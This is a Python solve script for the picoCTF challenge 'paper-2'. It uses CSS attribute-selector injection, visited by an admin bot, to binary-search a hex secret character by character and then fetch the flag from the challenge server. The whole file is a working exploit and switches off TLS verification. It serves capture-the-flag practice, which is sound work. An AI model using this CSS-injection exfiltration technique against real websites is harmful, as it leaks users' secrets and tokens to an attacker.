#!/usr/bin/env python3
"""paper-2 - CSS Binary Search - Gets the flag"""
import requests, time, urllib.parse, sys
BASE = "https://lonely-island.picoctf.net:52102"
HEX = "0123456789abcdef"
import urllib3; urllib3.disable_warnings()

def log(m): print(f"[{time.strftime('%H:%M:%S')}] {m}", flush=True)

def upload(content):
    for _ in range(3):
        try:
            r = requests.post(f"{BASE}/upload", files={"file":("f",content,"text/html")},
                            verify=False, allow_redirects=False, timeout=30)
            l = r.headers.get("Location","")
            if l: return l.split("/")[-1]
        except: pass
        time.sleep(1)
    return None

def wait_bot():
    log("Waiting for bot...")
    while True:
        try:
            r = requests.get(f"{BASE}/visit/1", verify=False, timeout=10)
            if "browser still open" not in r.text:
                return
        except: pass
        time.sleep(5)

def visit(fid):
    for _ in range(120):
        try:
            r = requests.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
            t = r.text.strip()
            if "visiting" in t: return True
            if "not found" in t: return False
        except: pass
        time.sleep(1)
    return False

def test_group(prefix, chars):
    """Test if secret starts with prefix + ANY of chars""" 
    css = "<style>" + ", ".join(f'body[secret^="{prefix}{c}"]' for c in chars) + "{background:url(/flag?secret=x);}</style>"
    enc = urllib.parse.quote(css)
    h = f'<html><head><meta http-equiv="refresh" content="0;url=/secret?payload={enc}"></head><body>x</body></html>'
    fid = upload(h)
    if not fid: return None
    if not visit(fid): return None  
    time.sleep(12)
    try:
        r = requests.get(f"{BASE}/flag?secret=x", verify=False, timeout=15)
        t = r.text.strip()
        if t == "nice try": return True
        if t == "wrong": return False
        if "picoCTF" in t: return t
    except: pass
    return None

def find_char(known):
    cand = list(HEX)
    while len(cand) > 1:
        mid = len(cand)//2
        left = cand[:mid]
        r = test_group(known, left)
        if r is True: cand = left
        elif r is False: cand = cand[mid:]
        elif isinstance(r, str) and "picoCTF" in r: return r
        else:
            log(f"  Retry group {''.join(left)}")
            wait_bot()
    return cand[0]

wait_bot()
known = ""
for pos in range(32):
    log(f"Pos {pos:2d}: '{known}'")
    c = find_char(known)
    if isinstance(c, str) and "picoCTF" in c:
        log(f"\nFLAG: {c}"); sys.exit(0)
    known += c
    log(f" => '{known}'")
    wait_bot()

log(f"\nSecret: {known}")
r = requests.get(f"{BASE}/flag?secret={known}", verify=False)
log(f"Flag: {r.text.strip()}")
